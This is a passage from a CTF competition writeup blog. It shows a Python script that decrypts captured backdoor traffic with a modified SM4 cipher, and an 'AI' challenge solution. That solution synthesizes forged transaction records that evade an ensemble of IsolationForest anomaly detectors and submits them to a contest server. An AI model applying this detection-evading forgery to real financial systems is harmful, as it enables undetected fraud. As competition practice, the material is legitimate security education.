"91fc3c4dc278b1afc5636adeca578f3fe37c16fa66fae433d0d7eb331e7926025ad84833f28fc2641bf05e058be36ed06b3ba79fb66a1ae4192c51152e87a1c6abf66f0a1038689d2137f94d6a686b946120ea2d6fbe312786411b701a353ab035de9c7dc81abfa0dfef55c14cd1f99e07cc2bccec85db48d820038d8c1273024cd80f99e761e2dc2ca5f79f97eb5e01c74a7807ba9f29d99338ea1962daba592f2f212ca8686cf37880755f82949cce1e38a7cd2c8f4a79e5a5b640375a94faa0dd2df11225df777845781f0562aab86e09effa9d6254ac8db8853036f680c37d9a047eafd0b65d7b8715cdd7f9becf3046afd113dc0b8b714b002cafc2482c4f240dab7cfa61ea30b3d4595b67563fde635bbd243f3ea8cca3d6bad779161939dd3acd3de84e9f0345f8e4c7b1dd0909922334bbbc0ccd412b8d8216337b515ad84833f28fc2641bf05e058be36ed08c073a5d9d24304eaf50c29d1f3cde1893acc5e4ba171ed4d1474d3f0046208ba565589ace3ecd59e248c22663b789ff5ff9eb73ea4fff8399159d10f689487d553333ce4ec0c0c568a5f532a015a6f1801f0d820a0b8a744b915248b842a2448d9b6d2d0493c7e8a32b86c05a26127a02bbb99ba83f410b1c2b9bbc1b5e39a5558f467eebd32b38a3e208c2534f74b450e412c2ab730ec45b224a2ba5255e24fd831db1d900c8a57967b8ad6993fb3a9b2de1d2d6093eb14a02ddd4cb29275b4cd80f99e761e2dc2ca5f79f97eb5e01ae78b840270ec94dd8eaeb7d15b9b74406f4e96257e0eec382482d4dcfb64257b9e83711e847957323fedb65b189afe150ae2213b7c9d2788dce7ba88cf8774a9bbe15c3832f0c136b1397209a7d6a9f37d3bc0a242f029d6a4feb9b26a55d786120ea2d6fbe312786411b701a353ab0c81a54b98f519ef41ce3775f5b2c26c7ad644797d69604a9fd412ae25a28aec737d3bc0a242f029d6a4feb9b26a55d786120ea2d6fbe312786411b701a353ab0158df499dc5f4de223e3dca72bbf66f48ac1fc75b1be3cc2e4de7d370f88778a006daefea44d62d389eff227e4d031124cd80f99e761e2dc2ca5f79f97eb5e01507836a14c3f3e83d0a317cd2ab8048eba52c6ca5e547ff797fca0cd47c62f4b7356b3bc38bc81e646000cf069b2be56d9fe59bcf4063d0a0363b9209c4f3860c90967283e1b364810145ed6e7525074a1a2527c05163cd8d49595c493a9bc5e5d480f143d8f892dfd8f90b3e8d3ea20352c9d0ad901cc079bf2a592ae4c58be125fff2fb31ecdcd95dc2fcdefdf1c6101dabec17b13f2d04eb8851a3115be66d1778dfb4003a9f705ad133b196c32404734c892cda46767181cf7a0a38fb8ac6e0a04a6bff4b1e8a7bfdabe5ddabbf62f934f8f91898a41dd0a0fd7c83eb55d27fe795766e9fcf20b8b885081848690e58d3748a157c7801a3d5c42db28cebf582760ac945ac0fc2b72edfc43c01c919b5a749a422da155198cbe9e3a2806a32a4e4a8590bbcf0496b0e13a8be7fbb69d55fc3541905d448499cd88edf0c58f59205e9f89a115e0ca9b5c3ebd9415c631acc7f6b9de54a40a9fa7d606f95e4cd62cd0cb2eb4feb350d04c46ce6f8b8d0eaf46208b3b4d4508812cd908bce78846ad5c20a6dbb14f7373dfce61976b85e58d3748a157c7801a3d5c42db28cebf75ec1d1089052336e2c805f6e1d401dc35b7bb0bf188e8a9c2e8567a3ae0ec3bf6b9c05a0b6a9673c89693fbe7894b0135481fbddaf394773fad605eae99f4600e956dd8d489eb2ed159c598fabec5b17c8df9c4b414a371aa84b77eefea1bb42418ea7fd3709e2ef4850ddae503e92a0b4ff34aa7020c999bac051005b26fa5a0f828b51e588aeca3e690e9c84ff682164a86379ddda02b1d92f0dee9a1d0cb9cbdf5432cc4b943ba474c4f5467500b0b31d077cf5047aa9384cf4b6757ca370a5e0604fcd15bfedaefe87179f97cf0efe63431c3b3540eb2e459cb8250fc1993bea701c61b61b7ffc13777b2d9f9dc57d229f0489d63280f8e8c73baeb70cada6aa30d3a91d0c8f4f2a26dd4e3e7ad0c99810245ae92a05893d4b74323a37247cc6c9c417f8082ccef101bd31acdc79c8a673396353a030358d2a3db37019672b8042929a68fea5ba9965e5145940355e00debe46e80b75dd31b646f39d4cb3e057bc64c8e3b39a7c6d3bfdd41a836ff87620ec931e8a490f0ad33048de50841a959f4baac6fb0e36b389f6f5ecb3925b04a5d37f37479c0ed02b23f38c64e44300433b5a0cbc4063760642bba08473e11ef2c7be2f6bc0ac99cca4792b17dfe4f3358455566bb4e3006a200a87466f4dafea0bfa7a420220ca5ec4f5e73d89784fce2cfc878df8f3609576975a58ce58d3748a157c7801a3d5c42db28cebf152ab441a154dfbd83e6e929e62be820e41688e06d47bde780960ef807b3fd78bdf05032d4aa84948b384d9afd9fc12c95169f9ee5c386f60e32374951be448e92d4853b4c8ae7fbc715f4562156ba86b5adc49e400e7c227c617a26bbd908a27896015cf6f8532e5c04b5030abe4f7f0f6c167ab0ea204e76fdfca5e6311fee6403bb60415e43af2a10de078a479a8c644709a3082176ffb04af8535796b3acf83bcd500f288a491101dcea576f1dd97ba6ce01d8f1de4e98135bf20f394129672538325aaded45fd604b388019b12df57ff11b010ba7c39dc7f04fd26b770806b46d91016bd16e126c8d3f6c874acfe42ee6bc7030e24c62e9901103458ebd44fced6e5064c2f19da84dfff4c62f6c1088c3bc411ab9ab0f7eb772b85958d94f1775cb597f36010c045326de15287a5ee634e93ce07e0ad0ea5c9cebc60308823d603ef85287de24fb532cbc577b8fd49553f3ca6067dd2b58467a749571247d6c20d005178494c3c9ec028297a8360248ecd4a8d4a9088a0b27faba386dca644709a3082176ffb04af8535796b3ac02f30c6c0d7cc594e2bcafb487e74f12157ce37c1553c6382b1689c659eaeb23672538325aaded45fd604b388019b12df57ff11b010ba7c39dc7f04fd26b770804245b989b54cced122e6e9e9551efd011a479cd8db04b5fdcdb0cb75ba0039c44fced6e5064c2f19da84dfff4c62f6c5f4161bc70501782795e73b2032071d9a205839af1b4b42d35f628f79847bf3cd80c3faa03cab06d8cbeae800ce724a7823d603ef85287de24fb532cbc577b8fa014e820aedef4bbd9685845951995982ccf1a4cef2497d36c1dd18bd968932e5e197f709a77d04aa112373cc4c1d0ab",
"4331cfda21eeab8922fcc7acced16d1a17b02e8d2d9dfee48dc8f18e0dbbb2e4c4547e39d8c4aa2418d9fca52c9c4770",
"7f4b0ef4806983f164af6f46b71d3fce1e3c0bd00c4dd162b72c156f0f3aecd2afcabf551e08380db6fd20316f8a2729",
"de7cc756e5c97fed18a72a95af102dac48dc0810752bd7755157e5909974cbe0ce87241e7f01e3169e7a763a22008029",
"7b82a7a9e2cacaa29b6e70cec2a3302a",
"f958a8cea6721e88d1882e0f16e4da4b"
]
for ciphertext in chiper_list:
plaintext = sm4_decrypt_ECB(key, ciphertext)
print(f"明文: {plaintext}")
print(f"明文(ASCII): {bytes.fromhex(plaintext).decode('utf-8', errors='ignore')}")

发送加密结果回服务器 SM4的Sbox换表，复制下来，编写脚本解密流量。

```
import binascii
class SM4:
# S盒
SBOX = [
 0xD6, 0x90, 0xE9, 0xFE, 0xCC, 0xE1, 0x3D, 0xB7, 0x16, 0xB6, 
 0x14, 0xC2, 0x28, 0xFB, 0x2C, 0x05, 0x2B, 0x67, 0x9A, 0x76, 
 0x2A, 0xBE, 0x04, 0xC3, 0xAA, 0x44, 0x13, 0x26, 0x49, 0x86, 
 0x06, 0x99, 0x9C, 0x42, 0x50, 0xF4, 0x91, 0xEF, 0x98, 0x7A, 
 0x33, 0x54, 0x0B, 0x43, 0xED, 0xCF, 0xAC, 0x62, 0xE4, 0xB3, 
 0x1C, 0xA9, 0xC9, 0x08, 0xE8, 0x95, 0x80, 0xDF, 0x94, 0xFA, 
 0x75, 0x8F, 0x3F, 0xA6, 0x47, 0x07, 0xA7, 0xFC, 0xF3, 0x73, 
 0x17, 0xBA, 0x83, 0x59, 0x3C, 0x19, 0xE6, 0x85, 0x4F, 0xA8, 
 0x68, 0x6B, 0x81, 0xB2, 0x71, 0x64, 0xDA, 0x8B, 0xF8, 0xEB, 
 0x0F, 0x4B, 0x70, 0x56, 0x9D, 0x35, 0x1E, 0x24, 0x0E, 0x5E, 
 0x63, 0x58, 0xD1, 0xA2, 0x25, 0x22, 0x7C, 0x3B, 0x01, 0x21, 
 0x78, 0x87, 0xD4, 0x00, 0x46, 0x57, 0x9F, 0xD3, 0x27, 0x52, 
 0x4C, 0x36, 0x02, 0xE7, 0xA0, 0xC4, 0xC8, 0x9E, 0xEA, 0xBF, 
 0x8A, 0xD2, 0x40, 0xC7, 0x38, 0xB5, 0xA3, 0xF7, 0xF2, 0xCE, 
 0xF9, 0x61, 0x15, 0xA1, 0xE0, 0xAE, 0x5D, 0xA4, 0x9B, 0x34, 
 0x1A, 0x55, 0xAD, 0x93, 0x32, 0x30, 0xF5, 0x8C, 0xB1, 0xE3, 
 0x1D, 0xF6, 0xE2, 0x2E, 0x82, 0x66, 0xCA, 0x60, 0xC0, 0x29, 
 0x23, 0xAB, 0x0D, 0x53, 0x4E, 0x6F, 0xD5, 0xDB, 0x39, 0xB8, 
 0x31, 0x11, 0x0C, 0x5A, 0xCB, 0x3E, 0x0A, 0x45, 0xE5, 0x94, 
 0x77, 0x5B, 0x8D, 0x6D, 0x48, 0x41, 0x10, 0xBD, 0x09, 0xC1, 
 0x4A, 0x89, 0x0D, 0x6E, 0x97, 0xA1, 0x1D, 0x16, 0x0A, 0xD9, 
 0x88, 0x6A, 0x96, 0xD1, 0x6B, 0x32, 0x02, 0x35, 0x46, 0x06, 
 0x7D, 0x65, 0x49, 0x8C, 0xF0, 0x3E, 0x2D, 0x7A, 0x15, 0xFF, 
 0x05, 0x8E, 0x01, 0x84, 0x3C, 0x3A, 0x38, 0x53, 0x87, 0x7B, 
 0x0B, 0x2B, 0x7E, 0x0F, 0xF6, 0x69, 0xA8, 0x5A, 0xB5, 0x4C, 
 0x1B, 0x39, 0x7F, 0x08, 0x8D, 0x1C
]

# 系统参数FK
FK = [0xa3b1bac6, 0x56aa3350, 0x677d9197, 0xb27022dc]

# 固定参数CK
CK = [
 0x00070e15, 0x1c232a31, 0x383f464d, 0x545b6269,
 0x70777e85, 0x8c939aa1, 0xa8afb6bd, 0xc4cbd2d9,
 0xe0e7eef5, 0xfc030a11, 0x181f262d, 0x343b4249,
 0x50575e65, 0x6c737a81, 0x888f969d, 0xa4abb2b9,
 0xc0c7ced5, 0xdce3eaf1, 0xf8ff060d, 0x141b2229,
 0x30373e45, 0x4c535a61, 0x686f767d, 0x848b9299,
 0xa0a7aeb5, 0xbcc3cad1, 0xd8dfe6ed, 0xf4fb0209,
 0x10171e25, 0x2c333a41, 0x484f565d, 0x646b7279
]

@staticmethod
def left_rotate(x, n):
 """循环左移"""
 return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF

@staticmethod
def tau(a):
 """非线性变换tau,应用S盒"""
 b0 = SM4.SBOX[(a >> 24) & 0xFF]
 b1 = SM4.SBOX[(a >> 16) & 0xFF]
 b2 = SM4.SBOX[(a >> 8) & 0xFF]
 b3 = SM4.SBOX[a & 0xFF]
 return (b0 << 24) | (b1 << 16) | (b2 << 8) | b3

@staticmethod
def l(byte):
 """线性变换L"""
 return byte ^ SM4.left_rotate(byte, 2) ^ SM4.left_rotate(byte, 10) ^ \
 SM4.left_rotate(byte, 18) ^ SM4.left_rotate(byte, 24)

@staticmethod
def l_prime(byte):
 """用于密钥扩展的线性变换L'"""
 return byte ^ SM4.left_rotate(byte, 13) ^ SM4.left_rotate(byte, 23)

@staticmethod
def t(byte):
 """合成变换T"""
 return SM4.l(SM4.tau(byte))

@staticmethod
def t_prime(byte):
 """用于密钥扩展的合成变换T'"""
 return SM4.l_prime(SM4.tau(byte))

@staticmethod
def _bytes_to_words(data):
 """将字节转换为字列表"""
 words = []
 for i in range(0, len(data), 4):
 #word = (data[i] << 24) | (data[i+1] << 16) | (data[i+2] << 8) | data[i+3]
 word = (data[i+3] << 24) | (data[i+2] << 16) | (data[i+1] << 8) | data[i]
 words.append(word)
 return words

@staticmethod
def _words_to_bytes(words):
 """将字列表转换为字节"""
 result = bytearray()
 for word in words:
 # result.append((word >> 24) & 0xFF)
 # result.append((word >> 16) & 0xFF)
 # result.append((word >> 8) & 0xFF)
 # result.append(word & 0xFF)

 result.append(word & 0xFF)
 result.append((word >> 8) & 0xFF)
 result.append((word >> 16) & 0xFF)
 result.append((word >> 24) & 0xFF) 
 return bytes(result)

@staticmethod
def key_expansion(key):
 """密钥扩展"""
 # 将密钥转换为4个32位字
 mk = SM4._bytes_to_words(key)
 k = [mk[i] ^ SM4.FK[i] for i in range(4)]

 rk = []
 for i in range(32):
 # 密钥扩展函数
 tmp = k[i+1] ^ k[i+2] ^ k[i+3] ^ SM4.CK[i]
 tmp = SM4.t_prime(tmp)
 k.append(k[i] ^ tmp)
 rk.append(k[i+4])

 return rk

@staticmethod
def _one_round(x, rk):
 """一轮加密/解密"""
 x0, x1, x2, x3 = x

 # F函数
 tmp = x1 ^ x2 ^ x3 ^ rk
 tmp = SM4.t(tmp)

 x4 = x0 ^ tmp

 return [x1, x2, x3, x4]

@staticmethod
def _crypt(input_data, rk):
 """加/解密核心函数"""
 # 将输入数据转换为4个32位字
 x = SM4._bytes_to_words(input_data)

 # 32轮迭代
 for i in range(32):
 x = SM4._one_round(x, rk[i])

 # 反序变换
 x = x[::-1]

 return SM4._words_to_bytes(x)

@staticmethod
def encrypt_block(plaintext, key):
 """加密一个块"""
 rk = SM4.key_expansion(key)
 return SM4._crypt(plaintext, rk)

@staticmethod
def decrypt_block(ciphertext, key):
 """解密一个块"""
 rk = SM4.key_expansion(key)
 # 解密时使用反序的轮密钥
 rk = rk[::-1]
 return SM4._crypt(ciphertext, rk)
def sm4_decrypt_ECB(hex_key, hex_ciphertext):
# 检查密钥长度
if len(hex_key) != 32:
 raise ValueError("密钥长度不符")
# 转换密钥和密文
key = binascii.unhexlify(hex_key)
ciphertext = binascii.unhexlify(hex_ciphertext)

# 检查密文长度是否为16字节的倍数
if len(ciphertext) % 16 != 0:
 raise ValueError("密文长度必须是16字节的倍数")

# 分块解密
plaintext_blocks = []
block_size = 16

for i in range(0, len(ciphertext), block_size):
 block = ciphertext[i:i+block_size]
 plaintext_block = SM4.decrypt_block(block, key)
 plaintext_blocks.append(plaintext_block)

# 合并所有块
plaintext = b''.join(plaintext_blocks)

return binascii.hexlify(plaintext).decode()
key = "ac46fb610b313b4f32fc642d8834b456"
chiper_list = [
"49b351855f211b85bd012f80ce8ed5b3",
"2cc5becb37ca595a89445461c6512efc",
"b863696da0c6bb28da46e09069dd644f",
"87e8faa921f3e67c530f1b6740a9d439794e426716d49f5e949d5d56f81ed54a97f6cc6752fcf7aa408a94e6a59029e7",
"b7c88bb0d92308a57f83d08a90ae024c",
"91fc3c4dc278b1afc5636adeca578f3fe37c16fa66fae433d0d7eb331e7926025ad84833f28fc2641bf05e058be36ed06b3ba79fb66a1ae4192c51152e87a1c6abf66f0a1038689d2137f94d6a686b946120ea2d6fbe312786411b701a353ab035de9c7dc81abfa0dfef55c14cd1f99e07cc2bccec85db48d820038d8c1273024cd80f99e761e2dc2ca5f79f97eb5e01c74a7807ba9f29d99338ea1962daba592f2f212ca8686cf37880755f82949cce1e38a7cd2c8f4a79e5a5b640375a94faa0dd2df11225df777845781f0562aab86e09effa9d6254ac8db8853036f680c37d9a047eafd0b65d7b8715cdd7f9becf3046afd113dc0b8b714b002cafc2482c4f240dab7cfa61ea30b3d4595b67563fde635bbd243f3ea8cca3d6bad779161939dd3acd3de84e9f0345f8e4c7b1dd0909922334bbbc0ccd412b8d8216337b515ad84833f28fc2641bf05e058be36ed08c073a5d9d24304eaf50c29d1f3cde1893acc5e4ba171ed4d1474d3f0046208ba565589ace3ecd59e248c22663b789ff5ff9eb73ea4fff8399159d10f689487d553333ce4ec0c0c568a5f532a015a6f1801f0d820a0b8a744b915248b842a2448d9b6d2d0493c7e8a32b86c05a26127a02bbb99ba83f410b1c2b9bbc1b5e39a5558f467eebd32b38a3e208c2534f74b450e412c2ab730ec45b224a2ba5255e24fd831db1d900c8a57967b8ad6993fb3a9b2de1d2d6093eb14a02ddd4cb29275b4cd80f99e761e2dc2ca5f79f97eb5e01ae78b840270ec94dd8eaeb7d15b9b74406f4e96257e0eec382482d4dcfb64257b9e83711e847957323fedb65b189afe150ae2213b7c9d2788dce7ba88cf8774a9bbe15c3832f0c136b1397209a7d6a9f37d3bc0a242f029d6a4feb9b26a55d786120ea2d6fbe312786411b701a353ab0c81a54b98f519ef41ce3775f5b2c26c7ad644797d69604a9fd412ae25a28aec737d3bc0a242f029d6a4feb9b26a55d786120ea2d6fbe312786411b701a353ab0158df499dc5f4de223e3dca72bbf66f48ac1fc75b1be3cc2e4de7d370f88778a006daefea44d62d389eff227e4d031124cd80f99e761e2dc2ca5f79f97eb5e01507836a14c3f3e83d0a317cd2ab8048eba52c6ca5e547ff797fca0cd47c62f4b7356b3bc38bc81e646000cf069b2be56d9fe59bcf4063d0a0363b9209c4f3860c90967283e1b364810145ed6e7525074a1a2527c05163cd8d49595c493a9bc5e5d480f143d8f892dfd8f90b3e8d3ea20352c9d0ad901cc079bf2a592ae4c58be125fff2fb31ecdcd95dc2fcdefdf1c6101dabec17b13f2d04eb8851a3115be66d1778dfb4003a9f705ad133b196c32404734c892cda46767181cf7a0a38fb8ac6e0a04a6bff4b1e8a7bfdabe5ddabbf62f934f8f91898a41dd0a0fd7c83eb55d27fe795766e9fcf20b8b885081848690e58d3748a157c7801a3d5c42db28cebf582760ac945ac0fc2b72edfc43c01c919b5a749a422da155198cbe9e3a2806a32a4e4a8590bbcf0496b0e13a8be7fbb69d55fc3541905d448499cd88edf0c58f59205e9f89a115e0ca9b5c3ebd9415c631acc7f6b9de54a40a9fa7d606f95e4cd62cd0cb2eb4feb350d04c46ce6f8b8d0eaf46208b3b4d4508812cd908bce78846ad5c20a6dbb14f7373dfce61976b85e58d3748a157c7801a3d5c42db28cebf75ec1d1089052336e2c805f6e1d401dc35b7bb0bf188e8a9c2e8567a3ae0ec3bf6b9c05a0b6a9673c89693fbe7894b0135481fbddaf394773fad605eae99f4600e956dd8d489eb2ed159c598fabec5b17c8df9c4b414a371aa84b77eefea1bb42418ea7fd3709e2ef4850ddae503e92a0b4ff34aa7020c999bac051005b26fa5a0f828b51e588aeca3e690e9c84ff682164a86379ddda02b1d92f0dee9a1d0cb9cbdf5432cc4b943ba474c4f5467500b0b31d077cf5047aa9384cf4b6757ca370a5e0604fcd15bfedaefe87179f97cf0efe63431c3b3540eb2e459cb8250fc1993bea701c61b61b7ffc13777b2d9f9dc57d229f0489d63280f8e8c73baeb70cada6aa30d3a91d0c8f4f2a26dd4e3e7ad0c99810245ae92a05893d4b74323a37247cc6c9c417f8082ccef101bd31acdc79c8a673396353a030358d2a3db37019672b8042929a68fea5ba9965e5145940355e00debe46e80b75dd31b646f39d4cb3e057bc64c8e3b39a7c6d3bfdd41a836ff87620ec931e8a490f0ad33048de50841a959f4baac6fb0e36b389f6f5ecb3925b04a5d37f37479c0ed02b23f38c64e44300433b5a0cbc4063760642bba08473e11ef2c7be2f6bc0ac99cca4792b17dfe4f3358455566bb4e3006a200a87466f4dafea0bfa7a420220ca5ec4f5e73d89784fce2cfc878df8f3609576975a58ce58d3748a157c7801a3d5c42db28cebf152ab441a154dfbd83e6e929e62be820e41688e06d47bde780960ef807b3fd78bdf05032d4aa84948b384d9afd9fc12c95169f9ee5c386f60e32374951be448e92d4853b4c8ae7fbc715f4562156ba86b5adc49e400e7c227c617a26bbd908a27896015cf6f8532e5c04b5030abe4f7f0f6c167ab0ea204e76fdfca5e6311fee6403bb60415e43af2a10de078a479a8c644709a3082176ffb04af8535796b3acf83bcd500f288a491101dcea576f1dd97ba6ce01d8f1de4e98135bf20f394129672538325aaded45fd604b388019b12df57ff11b010ba7c39dc7f04fd26b770806b46d91016bd16e126c8d3f6c874acfe42ee6bc7030e24c62e9901103458ebd44fced6e5064c2f19da84dfff4c62f6c1088c3bc411ab9ab0f7eb772b85958d94f1775cb597f36010c045326de15287a5ee634e93ce07e0ad0ea5c9cebc60308823d603ef85287de24fb532cbc577b8fd49553f3ca6067dd2b58467a749571247d6c20d005178494c3c9ec028297a8360248ecd4a8d4a9088a0b27faba386dca644709a3082176ffb04af8535796b3ac02f30c6c0d7cc594e2bcafb487e74f12157ce37c1553c6382b1689c659eaeb23672538325aaded45fd604b388019b12df57ff11b010ba7c39dc7f04fd26b770804245b989b54cced122e6e9e9551efd011a479cd8db04b5fdcdb0cb75ba0039c44fced6e5064c2f19da84dfff4c62f6c5f4161bc70501782795e73b2032071d9a205839af1b4b42d35f628f79847bf3cd80c3faa03cab06d8cbeae800ce724a7823d603ef85287de24fb532cbc577b8fa014e820aedef4bbd9685845951995982ccf1a4cef2497d36c1dd18bd968932e5e197f709a77d04aa112373cc4c1d0ab",
"4331cfda21eeab8922fcc7acced16d1a17b02e8d2d9dfee48dc8f18e0dbbb2e4c4547e39d8c4aa2418d9fca52c9c4770",
"7f4b0ef4806983f164af6f46b71d3fce1e3c0bd00c4dd162b72c156f0f3aecd2afcabf551e08380db6fd20316f8a2729",
"de7cc756e5c97fed18a72a95af102dac48dc0810752bd7755157e5909974cbe0ce87241e7f01e3169e7a763a22008029",
"7b82a7a9e2cacaa29b6e70cec2a3302a",
"f958a8cea6721e88d1882e0f16e4da4b"
]
for ciphertext in chiper_list:
plaintext = sm4_decrypt_ECB(key, ciphertext)
print(f"明文: {plaintext}")
print(f"明文(ASCII): {bytes.fromhex(plaintext).decode('utf-8', errors='ignore')}")
```

# AI

## The Silent Heist

```
给AI做AI（x
import pandas as pd
import numpy as np
from sklearn.ensemble import IsolationForest
from pwn import remote

io = remote("39.106.128.130", 30785)
source = pd.read_csv('public_ledger.csv')

print("-" * 60)
print("Phase I: Data Profiling")
print("-" * 60)

center = source.mean().values
spread = source.cov().values
deviation = source.std().values

print(f"Total entries: {len(source)}")
print(f"Mean of f0 (amount): {center[0]:.2f}")
print(f"Std of f0 (amount): {deviation[0]:.2f}")

print("\n" + "-" * 60)
print("Phase II: Ensemble Anomaly Detectors")
print("-" * 60)

detectors = []
specs = [
 {'trees': 100, 'noise': 0.001},
 {'trees': 100, 'noise': 0.005},
 {'trees': 100, 'noise': 0.01},
 {'trees': 200, 'noise': 0.001},
 {'trees': 200, 'noise': 0.005},
]

for cfg in specs:
 clf = IsolationForest(
 n_estimators=cfg['trees'],
 contamination=cfg['noise'],
 random_state=42,
 max_samples='auto'
 )
 clf.fit(source.values)
 detectors.append(clf)
 print(f" Built detector: trees={cfg['trees']}, noise={cfg['noise']}")

print("\n" + "-" * 60)
print("Phase III: Synthesizing Plausible Records")
print("-" * 60)

target_sum = 2100000
avg_val = center[0]
needed = int(target_sum / avg_val) + 500

print(f"Target sum: ${target_sum:,}")
print(f"Estimated count: {needed}")

np.random.seed(42)

batch = 20000
approved = []

while len(approved) < needed:
 candidates = np.random.multivariate_normal(center, spread, batch)
 consensus_ok = np.ones(batch, dtype=bool)
 for model in detectors:
 labels = model.predict(candidates)
 consensus_ok &= (labels == 1)
 passed = candidates[consensus_ok]
 approved.extend(passed.tolist())
 print(f" Generated: {batch} | Accepted: {len(passed)} | Total so far: {len(approved)}")

final_set = np.array(approved[:needed])
field_names = source.columns.tolist()
crafted_df = pd.DataFrame(final_set, columns=field_names)

print("\n" + "-" * 60)
print("Phase IV: Integrity & Consistency Checks")
print("-" * 60)

all_clear = True
for model in detectors:
 verdicts = model.predict(crafted_df.values)
 clean = np.sum(verdicts == 1)
 if clean < len(crafted_df):
 all_clear = False
 print(f" Detector result: {clean}/{len(crafted_df)} valid")
 else:
 print(f" Detector result: {clean}/{len(crafted_df)} valid ✓")

final_amount = crafted_df['f0'].sum()
print(f"\nAggregate amount: ${final_amount:,.2f}")

original_hashes = set(tuple(r) for r in source.values)
forged_hashes = set(tuple(r) for r in crafted_df.values)
overlap_count = len(original_hashes & forged_hashes)
print(f"Overlaps with original: {overlap_count}")

distinct_rows = len(crafted_df.drop_duplicates())
print(f"Distinct entries: {distinct_rows}/{len(crafted_df)}")

print("\n" + "-" * 60)
print("Phase V: Output & Submission")
print("-" * 60)

crafted_df.to_csv('fake_transactions.csv', index=False)
print("Synthetic ledger saved as fake_transactions.csv")

submission_blob = crafted_df.to_csv(index=False) + 'EOF'
with open('submit_data.txt', 'w') as f:
 f.write(submission_blob)
print("Submission payload written to submit_data.txt")

print("\n" + "-" * 60)
print("Process completed!")
print("-" * 60)
print(f"Records generated: {len(crafted_df)}")
print(f"Total value: ${final_amount:,.2f}")

with open("submit_data.txt", "r") as payload_file:
 payload = payload_file.read()
 io.recv()
 io.send(payload.encode())
 io.interactive()
```

#### 第五届“鹏城杯”联邦网络靶场协同攻防演练初赛 Writeup by X1cT34m

### 猜你喜欢

第五届“鹏城杯”联邦网络靶场协同攻防演练初赛 Writeup by X1cT34m

#### 第五届“鹏城杯”联邦网络靶场协同攻防演练初赛 Writeup by X1cT34m

2025“羊城杯”网络安全大赛 初赛 Writeup by X1cT34m

#### 2025“羊城杯”网络安全大赛 初赛 Writeup by X1cT34m

2025“湾区杯”网络安全大赛 初赛 Writeup by X1cT34m

#### 2025“湾区杯”网络安全大赛 初赛 Writeup by X1cT34m

“磐石行动”2025第三届全国高校网络安全攻防活动 复赛 Writeup by X1cT34m

#### “磐石行动”2025第三届全国高校网络安全攻防活动 复赛 Writeup by X1cT34m

“磐石行动”2025第三届全国高校网络安全攻防活动 初赛 Writeup by X1cT34m

#### “磐石行动”2025第三届全国高校网络安全攻防活动 初赛 Writeup by X1cT34m

ACTF 2025 Writeup by X1cT34m

#### ACTF 2025 Writeup by X1cT34m

### 发表评论 点击这里取消回复。

我真的不是自黑!

### 文章目录

1. Web 1.1. AI_WAF 1.2. dedecms 1.3. hellogate 1.4. Deprecated 1.5. EzJava 1.6. Redjs

1.1. AI_WAF

1.2. dedecms

1.3. hellogate

1.4. Deprecated

1.5. EzJava

1.6. Redjs

2. Reverse 2.1. Eternum 2.2. wasm-login 2.3. Babygame

2.1. Eternum

2.2. wasm-login

2.3. Babygame

3. Crypto 3.1. ECDSA 3.2. Ezflag 3.3. RSA_NestingDoll

3.1. ECDSA

3.2. Ezflag

3.3. RSA_NestingDoll

4. Misc 4.1. SnakeBackdoor-1 4.2. SnakeBackdoor-2 4.3. SnakeBackdoor-3 4.4. SnakeBackdoor-4 4.5. SnakeBackdoor-5 4.6. SnakeBackdoor-6

4.1. SnakeBackdoor-1

4.2. SnakeBackdoor-2

4.3. SnakeBackdoor-3

4.4. SnakeBackdoor-4

4.5. SnakeBackdoor-5

4.6. SnakeBackdoor-6

5. AI 5.1. The Silent Heist

5.1. The Silent Heist

### 热门文章

暂无文章

### 最新评论

### 标签云

Copyright © 2026 小绿草信息安全实验室 · Powered By WordPress · X1cT34m Theme

### 关注我们的公众号
